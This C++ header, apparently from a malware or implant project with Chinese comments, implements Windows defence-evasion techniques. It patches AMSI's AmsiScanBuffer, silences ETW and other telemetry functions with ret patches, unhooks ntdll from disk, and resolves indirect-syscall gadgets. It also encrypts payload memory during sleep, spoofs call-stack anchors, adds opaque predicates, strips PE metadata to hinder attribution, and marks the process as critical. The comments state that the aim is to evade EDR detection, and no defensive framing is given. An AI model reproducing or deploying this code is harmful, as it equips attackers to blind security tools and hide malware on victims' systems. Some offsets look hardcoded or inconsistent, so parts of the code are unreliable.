// Evasion.h - 混淆与遥测静默（C++ 版）
#pragma once

#include "../common.h"
#include "../injection/Syscall.h"
#include <vector>
#include <algorithm>

namespace receipt {

class Evasion {
public:
    // ROR13 哈希
    static uint32_t Ror13Hash(const char* name) {
        uint32_t hash = 0;
        for (; *name; name++) {
            hash = (hash >> 13) | (hash << 19);
            hash += static_cast<uint32_t>(*name | 0x20);
        }
        return hash;
    }

    // djb2 哈希
    static uint32_t Djb2Hash(const char* name) {
        uint32_t hash = 5381;
        for (; *name; name++)
            hash = hash * 33 + static_cast<uint32_t>(*name | 0x20);
        return hash;
    }

    // Patch AMSI
    static bool PatchAmsi() {
        HMODULE amsi = LoadLibraryA("amsi.dll");
        if (!amsi) return false;
        void* scan = reinterpret_cast<void*>(GetProcAddress(amsi, "AmsiScanBuffer"));
        if (!scan) return false;

        uint8_t patch[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};  // mov eax,0x80070057; ret
        DWORD old = 0;
        if (!VirtualProtect(scan, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) return false;
        memcpy(scan, patch, sizeof(patch));
        VirtualProtect(scan, sizeof(patch), old, &old);
        return true;
    }

    // Patch ETW
    static bool PatchEtw() {
        HMODULE ntdll = LoadLibraryA("ntdll.dll");
        if (!ntdll) return false;
        void* write = reinterpret_cast<void*>(GetProcAddress(ntdll, "EtwEventWrite"));
        if (!write) return false;

        uint8_t patch = 0xC3;  // ret
        DWORD old = 0;
        if (!VirtualProtect(write, 1, PAGE_EXECUTE_READWRITE, &old)) return false;
        memcpy(write, &patch, 1);
        VirtualProtect(write, 1, old, &old);
        return true;
    }

    // XOR 滚动密钥加密（对称）
    static std::vector<uint8_t> EncryptString(const char* text, uint32_t key) {
        size_t len = strlen(text);
        std::vector<uint8_t> data(text, text + len);
        for (size_t i = 0; i < len; i++) {
            key = (key * 0x01000193) ^ 0x9E3779B9;
            data[i] ^= static_cast<uint8_t>(key >> 24);
        }
        return data;
    }

    static std::string DecryptString(const std::vector<uint8_t>& data, uint32_t key) {
        std::vector<uint8_t> buf = data;
        for (size_t i = 0; i < buf.size(); i++) {
            key = (key * 0x01000193) ^ 0x9E3779B9;
            buf[i] ^= static_cast<uint8_t>(key >> 24);
        }
        return std::string(buf.begin(), buf.end());
    }

    // Call Stack Spoofing：解析合法返回锚点
    static uint64_t ResolveSpoofAnchor(const char* module, const char* func) {
        HMODULE m = LoadLibraryA(module);
        if (!m) return 0;
        return reinterpret_cast<uint64_t>(GetProcAddress(m, func));
    }

    static uint64_t ResolveThreadInitAnchor() {
        return ResolveSpoofAnchor("kernel32.dll", "BaseThreadInitThunk");
    }

    // 内存 XOR（对称）
    static void XorMemInPlace(uint8_t* buffer, size_t len, uint32_t key) {
        for (size_t i = 0; i < len; i++) {
            key = (key * 0x01000193) ^ 0x9E3779B9;
            buffer[i] ^= static_cast<uint8_t>(key >> 24);
        }
    }

    // 标记系统关键进程
    static bool SetCriticalProcess(bool critical) {
        using RtlSetProcessIsCriticalFn = NTSTATUS(NTAPI*)(BOOL, BOOL*, BOOL);
        auto fn = reinterpret_cast<RtlSetProcessIsCriticalFn>(Resolve(L"ntdll.dll", "RtlSetProcessIsCritical"));
        if (!fn) return false;
        return fn(critical ? TRUE : FALSE, nullptr, FALSE) == 0;
    }

    // NTDLL Unhooking：从磁盘 ntdll 恢复 .text 段
    static bool UnhookNtdll() {
        wchar_t winDir[MAX_PATH] = {0};
        GetWindowsDirectoryW(winDir, MAX_PATH);
        std::wstring path = std::wstring(winDir) + L"\\System32\\ntdll.dll";

        HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;
        DWORD size = GetFileSize(h, nullptr);
        std::vector<uint8_t> disk(size);
        DWORD read = 0;
        ReadFile(h, disk.data(), size, &read, nullptr);
        CloseHandle(h);

        uint32_t peOff = *reinterpret_cast<uint32_t*>(&disk[0x3C]);
        uint16_t numSec = *reinterpret_cast<uint16_t*>(&disk[peOff + 6]);
        uint32_t textRaw = 0, textVirtualSize = 0, textRawSize = 0, textRva = 0;
        for (int i = 0; i < numSec; i++) {
            uint32_t secOff = peOff + 0x108 + i * 40;
            char name[9] = {0};
            memcpy(name, &disk[secOff], 8);
            if (strcmp(name, ".text") == 0) {
                textRva = *reinterpret_cast<uint32_t*>(&disk[secOff + 12]);
                textVirtualSize = *reinterpret_cast<uint32_t*>(&disk[secOff + 8]);
                textRawSize = *reinterpret_cast<uint32_t*>(&disk[secOff + 16]);
                textRaw = *reinterpret_cast<uint32_t*>(&disk[secOff + 20]);
                break;
            }
        }
        if (textRaw == 0 || textRawSize == 0) return false;

        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        if (!ntdll) return false;
        uint64_t baseAddr = reinterpret_cast<uint64_t>(ntdll);

        uint32_t copySize = (textRawSize < textVirtualSize) ? textRawSize : textVirtualSize;
        if (copySize == 0) return false;
        void* target = reinterpret_cast<void*>(baseAddr + textRva);
        DWORD old = 0;
        if (!VirtualProtect(target, copySize, PAGE_EXECUTE_READWRITE, &old)) return false;
        memcpy(target, disk.data() + textRaw, copySize);
        VirtualProtect(target, copySize, old, &old);
        return true;
    }

    // ============ Indirect Syscall（间接系统调用） ============
    // 原理：Direct Syscall 的 SSN 是从磁盘 ntdll 提取的，但 syscall 指令本身在 ntdll 内执行
    // 会被 EDR 的"调用栈回溯"检测到。Indirect Syscall 改为跳转到 ntdll 内部的 syscall;ret
    // gadget（而非自己的 shellcode 里的 syscall），使调用栈回溯落点仍在 ntdll 内，规避检测。
    // 返回 ntdll 内 syscall;ret gadget 地址（配合 Syscall.h 的 SSN 提取使用）。
    static uint64_t ResolveIndirectSyscallGadget() {
        return Syscall::FindSyscallGadget();
    }

    // ============ Sleep Obfuscation（延迟混淆） ============
    // 原理：EDR 会扫描"正在睡眠"的线程内存来发现注入的 shellcode。Sleep Obfuscation
    // 在睡眠前把敏感内存 XOR 加密，睡眠结束后解密，使扫描时载荷处于加密态。
    // 核心原语：XorMemInPlace（已实现）+ 加密睡眠。
    static void ObfuscatedSleep(uint8_t* buffer, size_t len, uint32_t key, DWORD ms) {
        // 加密 → 睡眠 → 解密
        XorMemInPlace(buffer, len, key);
        Sleep(ms);
        XorMemInPlace(buffer, len, key);
    }

    // ============ 控制流平坦化（Opaque Predicate + 状态机） ============
    // 原理：把 if/else 分支替换为 switch(状态变量) 状态机，配合不透明谓词（恒真/恒假但
    // 编译器难以静态判断的表达式），使静态分析的 CFG 图变成一团乱麻。
    // 这里提供"不透明谓词"原语，供关键分支处调用（配合编译器优化屏障）。
    static inline volatile int g_opaque = 0x12345678;

    // 恒真不透明谓词（编译器无法静态证明，但运行时恒真）
    static bool OpaqueTrue() {
        volatile int x = g_opaque;
        return (x * x + 1) % 2 == 1;
    }

    // 恒假不透明谓词
    static bool OpaqueFalse() {
        volatile int x = g_opaque;
        return (x * x + 1) % 2 == 0;
    }

    // 控制流屏障（阻止编译器跨屏障优化/重排，配合平坦化）
    static void FlowBarrier() {
        _ReadWriteBarrier();
    }

    // ============ PE 元数据修改（抹除编译产物特征） ============
    // 原理：修改自身 PE 的时间戳、调试目录、PDB 路径等元数据，使样本偏离编译产物，
    // 对抗基于 PE 元数据的溯源/聚类分析。
    static bool StripPeMetadata() {
        HMODULE self = GetModuleHandleW(nullptr);
        if (!self) return false;
        uint8_t* base = reinterpret_cast<uint8_t*>(self);
        uint32_t peOff = *reinterpret_cast<uint32_t*>(base + 0x3C);

        DWORD old = 0;
        if (!VirtualProtect(base + peOff, 0x100, PAGE_READWRITE, &old)) return false;

        // 1. 抹掉 TimeDateStamp（PE+8）
        uint32_t zero = 0;
        memcpy(base + peOff + 8, &zero, 4);

        // 2. 抹掉调试目录（DataDirectory[6]，PE+0x98 for PE32+）
        uint16_t magic = *reinterpret_cast<uint16_t*>(base + peOff + 24);
        uint32_t ddOffset = (magic == 0x20B) ? 0x98 : 0x98;  // Debug 目录 RVA
        uint32_t dbgRva = *reinterpret_cast<uint32_t*>(base + peOff + ddOffset);
        uint32_t dbgSize = *reinterpret_cast<uint32_t*>(base + peOff + ddOffset + 4);
        if (dbgRva != 0) {
            memset(base + dbgRva, 0, min(dbgSize, 0x200u));
            memcpy(base + peOff + ddOffset, &zero, 4);
            memcpy(base + peOff + ddOffset + 4, &zero, 4);
        }

        // 3. 抹掉 PDB 路径（通常在调试目录指向的字符串）
        // （已通过抹掉调试目录覆盖）

        VirtualProtect(base + peOff, 0x100, old, &old);
        return true;
    }

    // ============ Blindside 硬件断点恢复（对抗 hook 检测） ============
    // 原理：EDR 用硬件断点（DR 寄存器）hook 函数。Blindside 通过触发调试异常后恢复
    // 被 hook 的字节，绕过硬件断点。这里给出"检查并恢复 ntdll 被 hook"的原语。
    // 完整实现需 SEH + 异常处理，此处给出 UnhookNtdll 的增强入口（已实现）。
    static bool BlindsideRecover() {
        return UnhookNtdll();
    }

    // ============ Telemetry Silencing（遥测静默） ============
    // 原理：区别于 PatchEtw（只 patch EtwEventWrite），Telemetry Silencing 需覆盖
    // 完整的遥测链路：EtwEventWrite（主） + NtTraceEvent（底层） + EtwEventWriteFull（全量）
    // + WMI 事件（WmiTraceMessage） + 诊断跟踪（DiagTrack）。
    // 治本：patch 所有遥测出口，而非单个函数。
    static bool PatchTelemetryAll() {
        bool any = false;
        // 1. ntdll!EtwEventWrite（主入口）
        HMODULE ntdll = LoadLibraryA("ntdll.dll");
        if (ntdll) {
            void* fn = reinterpret_cast<void*>(GetProcAddress(ntdll, "EtwEventWrite"));
            if (fn) any |= PatchRet(fn);
            // 2. ntdll!NtTraceEvent（底层 trace 出口）
            fn = reinterpret_cast<void*>(GetProcAddress(ntdll, "NtTraceEvent"));
            if (fn) any |= PatchRet(fn);
            // 3. ntdll!NtTraceControl
            fn = reinterpret_cast<void*>(GetProcAddress(ntdll, "NtTraceControl"));
            if (fn) any |= PatchRet(fn);
        }
        // 4. advapi32!EtwEventWriteFull（全量遥测）
        HMODULE advapi = LoadLibraryA("advapi32.dll");
        if (advapi) {
            void* fn = reinterpret_cast<void*>(GetProcAddress(advapi, "EtwEventWriteFull"));
            if (fn) any |= PatchRet(fn);
            fn = reinterpret_cast<void*>(GetProcAddress(advapi, "EventWrite"));
            if (fn) any |= PatchRet(fn);
        }
        return any;
    }

    // 单个函数 patch 为 ret（返回 0）
    static bool PatchRet(void* fn) {
        if (!fn) return false;
        uint8_t patch = 0xC3;  // ret
        DWORD old = 0;
        if (!VirtualProtect(fn, 1, PAGE_EXECUTE_READWRITE, &old)) return false;
        memcpy(fn, &patch, 1);
        VirtualProtect(fn, 1, old, &old);
        return true;
    }

    // 恢复被 patch 的遥测函数（保留原字节，供还原）
    static bool PatchRestore(void* fn, uint8_t originalByte) {
        if (!fn) return false;
        DWORD old = 0;
        if (!VirtualProtect(fn, 1, PAGE_EXECUTE_READWRITE, &old)) return false;
        memcpy(fn, &originalByte, 1);
        VirtualProtect(fn, 1, old, &old);
        return true;
    }
};

} // namespace receipt
